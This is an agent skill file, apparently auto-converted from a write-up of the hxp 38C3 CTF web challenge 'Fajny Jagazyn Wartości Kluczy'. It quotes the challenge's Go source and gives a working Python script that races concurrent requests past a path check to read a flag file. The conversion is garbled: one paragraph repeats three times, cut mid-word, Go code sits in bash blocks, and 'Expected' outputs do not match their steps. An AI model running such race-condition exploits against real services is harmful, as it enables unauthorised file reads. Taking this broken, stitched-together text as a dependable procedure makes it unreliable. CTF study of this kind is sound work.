---
id: challenge-fajny-jagazyn-warto-ci-kluczy-a9a981
name: Fajny Jagazyn Wartości Kluczy
description: Contributor: @siunam, @viky, @ozetta 9 solves / 556 points Author: @0xbb Overall difficulty for me (From 1-10 stars): ★★★★★★☆☆☆☆
category: web
triggers: [fajny jagazyn warto ci kluczy, command_injection, hxp 38 c 3 ctf, fajny, jagazyn, warto, kluczy]
tools: [burpsuite, python, strings, file]
artifacts: [.txt, .xz, .yml]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-72f14b4b9610
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Fajny Jagazyn Wartości Kluczy

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-72f14b4b9610.json` (`TECH-36748F42A9774999`)
**Source validation:** `imported`

## When to use

- Fajny Jagazyn Wartości Kluczy
- command_injection
- Hxp 38 C 3 CTF

## Steps

### 1. Enumeration

Index page: Burp Suite HTTP history: When we go to the index page, it responds us with "We booted a fresh web scale Key Value Store just for you 🥰 (Please enjoy it for the next 180 seconds)" and set a new session cookie. If we refresh the page with the cookie again, we are met with a 404 page: Not much we can do in here. Let's read this web application's source code! In this challenge, we can download a file: After digging it a little bit, we can have the following findings: 1. This web applicat

```bash
┌[siunam♥Mercury]-(~/ctf/hxp-38C3-CTF/Web/Fajny-Jagazyn-Wartości-Kluczy)-[2024.12.31|13:11:13(HKT)]
└> file Fajny\ Jagazyn\ Wartości\ Kluczy-ff7302985700444f.tar.xz
Fajny Jagazyn Wartości Kluczy-ff7302985700444f.tar.xz: XZ compressed data, checksum CRC64
┌[siunam♥Mercury]-(~/ctf/hxp-38C3-CTF/Web/Fajny-Jagazyn-Wartości-Kluczy)-[2024.12.31|13:11:15(HKT)]
└> tar xvf Fajny\ Jagazyn\ Wartości\ Kluczy-ff7302985700444f.tar.xz
Fajny Jagazyn Wartości Kluczy/
Fajny Jagazyn Wartości Kluczy/Dockerfile
Fajny Jagazyn Wartości Kluczy/kv.go
Fajny Jagazyn Wartości Kluczy/compose.yml
Fajny Jagazyn Wartości Kluczy/flag.txt
Fajny Jagazyn Wartości Kluczy/frontend.go
```

**Expected:** var backends sync.Map [...] func main() { http.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) { session := "" if cookie, err := r.Cookie("session"); err == nil { session = cookie.Value } proxy, ok := backends.Load(session) if !ok { cookie := &http.Cookie{Name: "session", Value: NewKV(), Path: "/", Expires: time.Now().Add(180 * time.Second)} http.SetCookie(w, cookie) w.Write([]byte("We booted a fresh web scale Key Value Store just for you 🥰 (Please enjoy it for the next 180 seconds)

### 2. Enumeration (command 2)

Index page: Burp Suite HTTP history: When we go to the index page, it responds us with "We booted a fresh web scale Key Value Store just for you 🥰 (Please enjoy it for the next 180 seconds)" and set a new session cookie. If we refresh the page with the cookie again, we are met with a 404 page: Not much we can do in here. Let's read this web application's source code! In this challenge, we can download a file: After digging it a little bit, we can have the following findings: 1. This web applicat

```bash
func NewKV() string {
    bytes := make([]byte, 32)
    if _, err := rand.Read(bytes); err != nil {
        return ""
    }
    session := hex.EncodeToString(bytes)

    go func() {
        cmd := exec.Command("./kv")
        cmd.Env = append(os.Environ(), "SESSION="+session)

        cmd.Run()
        backends.Delete(session)
    }()

    url, err := url.Parse("http://" + session)
    if err != nil {
        return ""
    }
    proxy := httputil.NewSingleHostReverseProxy(url)
    proxy.Transport = transport

    backends.Store(session, proxy)
    return session
}
```

**Expected:** var backends sync.Map [...] func main() { http.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) { session := "" if cookie, err := r.Cookie("session"); err == nil { session = cookie.Value } proxy, ok := backends.Load(session) if !ok { cookie := &http.Cookie{Name: "session", Value: NewKV(), Path: "/", Expires: time.Now().Add(180 * time.Second)} http.SetCookie(w, cookie) w.Write([]byte("We booted a fresh web scale Key Value Store just for you 🥰 (Please enjoy it for the next 180 seconds)

### 3. Enumeration (command 3)

Index page: Burp Suite HTTP history: When we go to the index page, it responds us with "We booted a fresh web scale Key Value Store just for you 🥰 (Please enjoy it for the next 180 seconds)" and set a new session cookie. If we refresh the page with the cookie again, we are met with a 404 page: Not much we can do in here. Let's read this web application's source code! In this challenge, we can download a file: After digging it a little bit, we can have the following findings: 1. This web applicat

```bash
http.HandleFunc("/get", func(w http.ResponseWriter, r *http.Request) {
    name := r.URL.Query().Get("name")
    if err = checkPath(name); err != nil {
        http.Error(w, "checkPath :(", http.StatusInternalServerError)
        return
    }

    file, err := os.Open(name)
    if err != nil {
        http.Error(w, "Open :(", http.StatusInternalServerError)
        return
    }

    data, err := io.ReadAll(io.LimitReader(file, 1024))
    if err != nil {
        http.Error(w, "ReadAll :(", http.StatusInternalServerError)
        return
    }

    w.Write(data)
})
```

**Expected:** var backends sync.Map [...] func main() { http.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) { session := "" if cookie, err := r.Cookie("session"); err == nil { session = cookie.Value } proxy, ok := backends.Load(session) if !ok { cookie := &http.Cookie{Name: "session", Value: NewKV(), Path: "/", Expires: time.Now().Add(180 * time.Second)} http.SetCookie(w, cookie) w.Write([]byte("We booted a fresh web scale Key Value Store just for you 🥰 (Please enjoy it for the next 180 seconds)

### 4. Exploitation

Armed with the above information, we can try to win the race condition with the following steps: 1. Send a GET request to /get with parameter name=anything, this will assign err with nil. 2. Send a GET request to /get with parameter name=/home/ctf/flag.txt, hopefully err will still be nil. To automate the above steps, I have written the following Python solve script: solve.py Note: I couldn't get it work on the remote instance. Maybe the infra is downscaled.

```python
#!/usr/bin/env python3
import aiohttp
import asyncio
import time

class Solver:
    def __init__(self, baseUrl):
        self.baseUrl = baseUrl
        self.READ_FILE_ENDPOINT = f'{self.baseUrl}/get'
        self.VALID_CHECK_PARAMETER = '?name=anything'
        self.INVALID_CHECK_PARAMETER = '?name=/home/ctf/flag.txt'
        self.RACE_CONDITION_JOBS = 100

    async def setSessionCookie(self, session):
        await session.get(self.baseUrl)

    async def raceValidationCheck(self, session, parameter):
        url = f'{self.READ_FILE_ENDPOINT}{parameter}'
        async with session.get(url) as response:
            return await response.text()

    async def raceCondition(self, session):
        tasks = list()
        for _ in range(self.RACE_CONDITION_JOBS):
            tasks.append(self.raceValidationCheck(session, self.VALID_CHECK_PARAMETER))
            tasks.append(self.raceValidationCheck(session, self.INVALID_CHECK_PARAMETER))
        return await asyncio.gather(*tasks)

    async def solve(self):
        async with aiohttp.ClientSession() as session:
            await self.setSessionCookie(session)
            await asyncio.sleep(1) # wait for the reverse proxy creation

            attempts = 1
            finishedRaceConditionJobs = 0
            while True:
                print(f'[*] Attempts #{attempts} - Finished race condition jobs: {finishedRaceConditionJobs}', end='\r')

                results = await self.raceCondition(session)
                attempts += 1
                finishedRaceConditionJobs += self.RACE_CONDITION_JOBS
                for result in results:
                    if '<REDACTED_FLAG>' not in result:
                        continue

                    print(f'\n[+] We won the race window! Flag: {result.strip()}')
                    exit(0)

if __name__ == '__main__':
    baseUrl = 'http://localhost:8088' # for local testing
    # baseUrl = 'http://{target_ip}:8088'
    solver = Solver(baseUrl)

    asyncio.run(solver.solve())
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/hxp-38C3-CTF/Web/Fajny-Jagazyn-Wartości-Kluczy)-[2024.12.31|14:07:17(HKT)] └> python3 solve.py [*] Attempts #111 - Finished race condition jobs: 11000 [+] We won the race window! Flag: <REDACTED_FLAG>

## Placeholders to review

`HKT`, `CRC64`, `SESSION`, `READ_FILE_ENDPOINT`, `VALID_CHECK_PARAMETER`, `INVALID_CHECK_PARAMETER`, `RACE_CONDITION_JOBS`, `REDACTED_FLAG`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
